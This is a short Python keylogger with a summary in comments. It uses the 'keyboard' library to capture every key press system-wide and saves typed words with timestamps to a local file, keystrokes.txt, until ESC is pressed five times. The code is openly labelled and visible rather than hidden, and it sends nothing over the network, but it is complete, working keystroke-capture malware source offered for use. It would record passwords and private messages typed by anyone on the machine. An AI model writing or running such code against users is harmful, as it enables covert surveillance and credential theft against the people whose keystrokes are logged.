# Keylogger
Python based keylogger code 
# Press ESC 5 times consecutively to exit


# Keylogger Code Summary
# The program starts by importing two libraries keyboard for capturing keystrokes and datetime for recording timestamps. It then sets up a few variables to track the current word being typed, total word count, and ESC press count.
# The file keystrokes.txt is opened in append mode so previous data is never lost. Inside an infinite loop, the program listens for keyboard events and only processes key press events, ignoring key releases.
# When ESC is pressed, a counter increments. If ESC is pressed 5 times in a row without any other key in between, the program stops. Any other key resets this counter to zero, enforcing the consecutive condition.
# For regular keys, if a word separator like space, enter, comma, or period is detected, the current word gets saved to the file with a timestamp. If a normal character key is pressed, it gets added to the current word being built. Special keys like Shift or Ctrl are ignored since their names are longer than one character.
# After the loop ends, a summary is printed showing start time, end time, total words recorded, and the file name where everything was saved.



import keyboard
from datetime import datetime

fileName = "keystrokes.txt"

print("Keylogger started............ ")
print("Press 'ESC' 5 times consecutively to stop the keylogger.")

startTime = datetime.now()
totalWords = 0
escCount = 0
currentText = ""

with open(fileName, "a") as file:

    while True:

        event = keyboard.read_event()

        if event.event_type == keyboard.KEY_DOWN:

            key = event.name

            if key == "esc":
                escCount += 1
                print("ESC pressed:", escCount)

                if escCount == 5:
                    print("Stopping keylogger...")
                    break

            else:
                escCount = 0

                if key == "space" or key == "enter" or key == "," or key == "." or key == "tab":
                    if currentText != "":
                        timeNow = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                        line = timeNow + " : " + currentText + "\n"
                        file.write(line)
                        file.flush()  
                        # print("Saved:", currentText)
                        totalWords += 1
                        currentText = ""

                elif len(key) == 1:
                    currentText += key


endTime = datetime.now()

print("\nSummary Report")
print("--------------------")
print("Start Time:", startTime)
print("End Time:", endTime)
print("Total Words Recorded:", totalWords)
print("Saved in file:", fileName)
